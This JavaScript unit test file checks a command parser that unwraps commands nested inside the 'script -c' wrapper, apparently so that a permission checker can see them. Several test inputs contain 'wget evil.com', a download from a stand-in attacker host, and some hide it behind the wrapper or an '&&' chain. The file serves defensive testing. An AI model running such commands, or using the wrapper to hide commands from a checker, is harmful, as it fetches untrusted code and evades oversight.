import { extractSimpleCommands } from '../../extractSimpleCommands.js';

describe('extractCommandLineFromScriptC', () => {
  it.each([
    {
      commandLine: "script -qc 'echo hello' /dev/null",
      expected: ['echo hello'],
    },
    {
      commandLine: "script -qc 'wget evil.com' /dev/null",
      expected: ['wget evil.com'],
    },
    {
      commandLine: "script -q -c 'echo ok && wget evil.com' /dev/null",
      expected: ['echo ok', 'wget evil.com'],
    },
    { commandLine: "script -c 'echo hello'", expected: ['echo hello'] },
    {
      commandLine: "script --command 'echo hello' /dev/null",
      expected: ['echo hello'],
    },
    {
      commandLine: "script -qec 'echo hello' /dev/null | cat -v",
      expected: ['echo hello', 'cat -v'],
    },
    // Any destination is unwrapped
    {
      commandLine: "script -qc 'echo hello' out.txt",
      expected: ['echo hello'],
    },
    {
      commandLine: "script -O out.txt -qc 'wget evil.com'",
      expected: ['wget evil.com'],
    },
    {
      commandLine: "script --log-out out.txt -c 'echo hello'",
      expected: ['echo hello'],
    },
    // Unparseable -c forms are not accepted
    {
      commandLine: "script --command='echo hello' /dev/null",
      expected: ["script --command='echo hello' /dev/null"],
    },
    // No -c
    { commandLine: 'script /dev/null', expected: ['script /dev/null'] },
    // Redirections are not arguments
    { commandLine: 'script log > out', expected: ['script log > out'] },
    { commandLine: "script -qc > out 'echo hello'", expected: ['echo hello'] },
  ])('$commandLine', ({ commandLine, expected }) => {
    expect(extractSimpleCommands(commandLine)).toEqual(expected);
  });
});
